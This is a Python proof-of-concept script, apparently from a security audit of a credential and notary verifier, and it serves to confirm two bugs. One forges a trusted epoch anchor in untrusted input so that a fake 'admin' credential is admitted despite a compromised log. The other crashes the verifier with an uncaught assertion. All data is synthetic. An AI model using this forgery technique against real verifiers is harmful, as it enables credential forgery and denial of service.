#!/usr/bin/env python3
"""
PoC 02 (BLOCKER + HIGH):
  2A (BLOCKER): Untrusted Presenter-Supplied `log_ctx["trusted_epoch_anchor"]` Bypasses
      `0x14` UTXO Chain, `LOG_COMPROMISED` Predecessor Closures, `expected_log_id`, and
      `predecessor_terminal_denials_root` Revocation Inheritance across `verify_credential`,
      `verify_notary_act`, `verify_release`, and `verify_invocation` (`notary_log_ctx`).
  2B (HIGH): Uncaught `AssertionError` DoS Crash at `_verify_log_tracked_item:10195` Under
      Legitimate Verifier-Pinned `TrustedEpochAnchor` Cross-Handover.

Citations:
  - tools/seallink_verifier.py:8901-8914, 8950-8973, 8988-9013, 10072, 10148-10195, 13389
  - vectors/RUNNERS.md:185-189
"""

from __future__ import annotations

import copy
import hashlib
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
NOW = 1800000000


def _h(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def _sign_env(payload: dict, sk: bytes) -> dict:
    pk = sl.xonly_pubkey(sk)
    return {
        "payload": payload,
        "signatures": {
            "policy": {"m": 1, "pks": [pk]},
            "sigs": [{"pk": pk, "sig": sl.schnorr_sign(sl.signing_digest(payload), sk)}],
        },
    }


def poc_2a_untrusted_log_ctx_epoch_anchor_bypass() -> None:
    print("=== PoC 2A: Untrusted log_ctx['trusted_epoch_anchor'] Full Bypass ===")
    iss_own_sk = sl.deterministic_privkey("poc2a-iss-own")
    iss_own_pol = {"kind": "key", "pk": sl.compressed_pubkey(iss_own_sk)}
    iss_cred_sk = sl.deterministic_privkey("poc2a-iss-cred")
    iss_cred_pk = sl.xonly_pubkey(iss_cred_sk)

    iss_reg = {"txid": _h("poc2a-iss-reg"), "vout": 0}
    issuer_pin = {
        "name": "id/compromised-ca",
        "registration": iss_reg,
        "owner_policy": iss_own_pol,
        "role_policy": {"m": 1, "pks": [iss_cred_pk]},
    }

    # Victim / Compromised log L1 (permanently closed LOG_COMPROMISED in verifier's FencedJournal!)
    l1_gen = {"txid": _h("poc2a-l1-gen"), "vout": 0}
    l1_id = sl.compute_log_id("main", GENESIS, "cred", "id/compromised-ca", iss_reg, l1_gen)

    # Attacker invents a completely nonexistent genesis outpoint for fake epoch L2!
    fake_l2_gen = {"txid": _h("poc2a-nonexistent-genesis"), "vout": 0}
    l2_id = sl.compute_log_id("main", GENESIS, "cred", "id/compromised-ca", iss_reg, fake_l2_gen, l1_id, sl.SMT_EMPTY_ROOT)

    alice_own_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc2a-alice"))}
    alice_reg = {"txid": _h("alice-reg"), "vout": 0}
    # Forged credential anchored in fake L2
    cred_payload = {
        "type": "seallink-credential/1",
        "network": "main",
        "genesis": GENESIS,
        "issuer": issuer_pin,
        "credential_kind": "education/diploma",
        "subject": {"mode": "name", "name_pin": {"name": "id/alice", "registration": alice_reg, "owner_policy": alice_own_pol}},
        "claims": {"role": "admin"},
        "issued_at": NOW - 3600,
        "not_before_height": 750100,
        "lifecycle": "log_tracked",
        "log_id": l2_id,
    }
    cred_env = _sign_env(cred_payload, iss_cred_sk)
    cred_id = sl.object_id(cred_payload)
    cred_ca = sl.content_addr(cred_env)

    # Batch Merkle tree containing ONLY our forged credential
    leaf_item = sl.log_entry_digest(0x01, cred_ca)
    batch_root, batch_proofs = sl.build_merkle_tree([leaf_item])
    batch_proof = batch_proofs[leaf_item]

    # Empty denials SMT (wipes ALL revocations from L1!)
    denials_root = sl.SMT_EMPTY_ROOT
    cred_key = f"cred:{cred_id}|*"
    denial_non_incl = sl.smt_prove({}, cred_key)

    # Fake seq=1 anchor (NEVER existed on chain!)
    fake_cp1_txid = _h("poc2a-nonexistent-cp1-tx")
    fake_cp1_oid = _h("poc2a-nonexistent-cp1-oid")
    fake_cp1_sid = _h("poc2a-nonexistent-cp1-sid")
    cp1_leaf = sl.log_entry_digest(0x02, fake_cp1_sid)
    cp_root_at_2, _ = sl.build_merkle_tree([cp1_leaf])

    # Single isolated on-chain tx for seq=2 (ZERO UTXO chain back to fake_l2_gen or fake_cp1_txid!)
    cp2_txid = _h("poc2a-isolated-cp2-tx")
    l2_next_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc2a-l2-next"))}
    l2_next_spk = sl.compile_script_policy(l2_next_pol)[0].hex()
    cp2_payload = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "issuer": issuer_pin,
        "role": "cred",
        "log_id": l2_id,
        "genesis_seal_outpoint": fake_l2_gen,
        "seq": 2,
        "prev_log_outpoint": {"txid": fake_cp1_txid, "vout": 1},
        "prev_checkpoint_id": fake_cp1_oid,
        "batch_root": batch_root,
        "batch_count": 1,
        "cumulative_entries_count": 1,
        "denials_root": denials_root,
        "checkpoints_root": cp_root_at_2,
        "terminal": False,
        "next_log_policy": l2_next_pol,
        "next_log_vout": 1,
        "predecessor_log_id": l1_id,
    }
    cp2_env = _sign_env(cp2_payload, iss_cred_sk)
    cp2_ca = sl.content_addr(cp2_env)
    cp2_oid = sl.object_id(cp2_payload)
    cp2_sid = sl.checkpoint_state_id(cp2_payload)
    opret_cp2 = sl.encode_opreturn(0x14, cp2_ca).hex()

    # Attacker injects self-consistent forged TrustedEpochAnchor INSIDE untrusted log_ctx!
    forged_anchor = {
        "log_id": l2_id,
        "issuer_name": "id/compromised-ca",
        "issuer_registration": iss_reg,
        "genesis_seal_outpoint": fake_l2_gen,
        "checkpoint_state_id": cp2_sid,
        "checkpoint_txid": cp2_txid,
        "denials_root": denials_root,
        "predecessor_log_id": l1_id,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
    }

    tip_h = 750200
    tip_hash = _h("poc2a-tip")
    nh = sv.make_name_history(
        "id/compromised-ca",
        iss_reg,
        iss_own_pol,
        {"link": {"cred": iss_cred_pk}},
        first_height=749900,
        update_height=750000,
    )
    nh_alice = sv.make_name_history(
        "id/alice",
        alice_reg,
        alice_own_pol,
        {},
        first_height=749900,
        update_height=750000,
    )
    cp2_blk = _h("poc2a-blk-750150")
    l2_prev_cpk = sl.compressed_pubkey(sl.deterministic_privkey("poc2a-l2-prev"))
    l2_prev_spk = sl.compile_script_policy({"kind": "key", "pk": l2_prev_cpk})[0].hex()
    fake_sig = (b"\x30\x44\x02\x20" + b"\x01" * 32 + b"\x02\x20" + b"\x02" * 32 + b"\x01").hex()
    ch = {
        "network": "main",
        "genesis": GENESIS,
        "node_reachable": True,
        "in_ibd": False,
        "txindex": True,
        "tip_height": tip_h,
        "best_header_height": tip_h,
        "tip_hash": tip_hash,
        "tip_header_time": NOW - 60,
        "tip_median_time_past": NOW - 300,
        "tip_first_sight": NOW - 30,
        "now": NOW,
        "clock_watermark": NOW - 10,
        "credible_utc_interval": [NOW - 60, NOW + 60],
        "comparison_peers": [{"id": "peer-1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
        "observation_bracket": {
            "attempts": 1,
            "consistent": True,
            "start": {"hash": tip_hash, "height": tip_h, "now": NOW},
            "end": {"hash": tip_hash, "height": tip_h, "now": NOW},
            "pre_effect_rechecked": True,
        },
        "rebracket_tip": {"hash": tip_hash, "height": tip_h, "header_time": NOW - 60, "first_sight": NOW - 30, "now": NOW},
        "blocks": {tip_hash: tip_h, cp2_blk: 750150, _h("poc2a-blk-750140"): 750140},
        "txs": {
            # Notice: fake_l2_gen DOES NOT EVEN EXIST in chain.txs, and fake_cp1_txid is an ordinary non-0x14 UTXO!
            fake_cp1_txid: {
                "confirmed_height": 750140,
                "block_hash": _h("poc2a-blk-750140"),
                "in_mempool": False,
                "inputs": [],
                "outputs": {"1": {"script_pubkey_hex": l2_prev_spk, "spent_by_txid": cp2_txid}},
            },
            cp2_txid: {
                "confirmed_height": 750150,
                "block_hash": cp2_blk,
                "in_mempool": False,
                "inputs": [
                    {
                        "prev_txid": fake_cp1_txid,
                        "prev_vout": 1,
                        "script_sig_hex": "",
                        "prevout_script_pubkey_hex": l2_prev_spk,
                        "witness": [fake_sig, l2_prev_cpk],
                    }
                ],
                "outputs": {
                    "0": {"script_pubkey_hex": opret_cp2},
                    "1": {"script_pubkey_hex": l2_next_spk},
                },
                "opreturn_hex": opret_cp2,
                "opreturns": [{"script_pubkey_hex": opret_cp2, "value_sat": 0}],
            }
        },
        "names": {"id/compromised-ca": nh, "id/alice": nh_alice},
        "name_registrations": {"id/compromised-ca": [nh], "id/alice": [nh_alice]},
    }
    for lins in ch["name_registrations"].values():
        for rec in lins:
            for u in rec["updates"]:
                bh = _h(f"poc2a-blk-{u['confirmed_height']}")
                u["block_hash"] = bh
                ch["blocks"][bh] = u["confirmed_height"]

    # Verifier's FencedJournal already has L1 permanently closed LOG_COMPROMISED!
    j = sv.FencedJournal(_h("journal-2a"), chain_scope=("main", GENESIS))
    j.append(
        "closure",
        {
            "cause": "LOG_COMPROMISED",
            "observed_at": NOW - 1000,
            "observed_height": 750100,
            "subject": {"subject_kind": "log", "log_id": l1_id, "role": "cred"},
        },
    )

    untrusted_log_ctx = {
        "checkpoint": cp2_env,
        "checkpoint_txid": cp2_txid,
        "batch_proof": batch_proof,
        "head_checkpoint": cp2_env,
        "head_checkpoint_txid": cp2_txid,
        "smt_proof": denial_non_incl,
        "trusted_epoch_anchor": forged_anchor,  # ATTACKER-SUPPLIED inside untrusted wire log_ctx!
    }

    v = sv.Tier1Verifier(require_jsonschema=True)
    # Verifier explicitly pins expected_log_id=l1_id AND passes NO policy trusted_epoch_anchor!
    res = v.verify_credential(
        cred_env,
        None,
        sv.ChainView(ch),
        journal=j,
        log_ctx=untrusted_log_ctx,
        expected_log_id=l1_id,
    )
    print(f"  L1 closed in journal   : {j.lookup_closure({'subject_kind': 'log', 'log_id': l1_id, 'role': 'cred'}) is not None}")
    print(f"  expected_log_id pinned : {l1_id}")
    print(f"  fake_l2_gen on chain   : {fake_l2_gen['txid'] in ch['txs']}")
    print(f"  verify_credential(...) : {res.verdict} (refusal={res.refusal_code})")
    assert res.verdict == "ADMIT", f"Expected buggy ADMIT, got {res}"
    print("  CONFIRMED: Presenter-injected log_ctx['trusted_epoch_anchor'] bypassed LOG_COMPROMISED, 0x14 UTXO chain, expected_log_id, and revocation inheritance!\n")


def poc_2b_trusted_epoch_anchor_cross_handover_assertion_crash() -> None:
    print("=== PoC 2B: Uncaught AssertionError Crash at _verify_log_tracked_item:10195 ===")
    sec = json.loads((ROOT / "vectors" / "security-conformance.json").read_text(encoding="utf-8"))
    case = next(c for c in sec["cases"] if c["id"] == "d13-blk5-handover-inherited-smt-revocation-refuse")
    inp = copy.deepcopy(case["inputs"])
    lctx = inp["log_ctx"]
    hcp = lctx["head_checkpoint"]
    hcp_p = hcp["payload"]
    hcp_txid = lctx["head_checkpoint_txid"]
    ch = inp["chain"]

    # Verifier legitimately pins a policy TrustedEpochAnchor on successor epoch L2 (predecessor_log_id == L1)
    pred_cp_p = lctx["predecessor_chain"][0]["checkpoint"]["payload"]
    policy_anchor = {
        "log_id": hcp_p["log_id"],
        "issuer_name": hcp_p["issuer"]["name"],
        "issuer_registration": hcp_p["issuer"]["registration"],
        "genesis_seal_outpoint": hcp_p["genesis_seal_outpoint"],
        "checkpoint_state_id": sl.checkpoint_state_id(hcp_p),
        "checkpoint_txid": hcp_txid,
        "denials_root": hcp_p["denials_root"],
        "predecessor_log_id": pred_cp_p["log_id"],
        "predecessor_terminal_denials_root": pred_cp_p["denials_root"],
    }
    # Untrusted presenter submits the L1-anchored notary act against L2's head_checkpoint WITHOUT predecessor_chain!
    lctx.pop("predecessor_chain", None)
    lctx.pop("trusted_epoch_anchor", None)

    v = sv.Tier1Verifier(require_jsonschema=True)
    crashed = False
    try:
        v.verify_notary_act(
            inp["notary"],
            None,
            sv.ChainView(ch),
            log_ctx=lctx,
            trusted_epoch_anchor=policy_anchor,
        )
    except AssertionError as exc:
        crashed = True
        print(f"  Raised uncaught AssertionError: {exc!r} (tools/seallink_verifier.py:10195)")
    assert crashed, "Expected uncaught AssertionError at seallink_verifier.py:10195!"
    print("  CONFIRMED: Untrusted presenter crashes verifier process with AssertionError!")


if __name__ == "__main__":
    poc_2a_untrusted_log_ctx_epoch_anchor_bypass()
    poc_2b_trusted_epoch_anchor_cross_handover_assertion_crash()
    print("\nALL PoC 02 CHECKS CONFIRMED.")
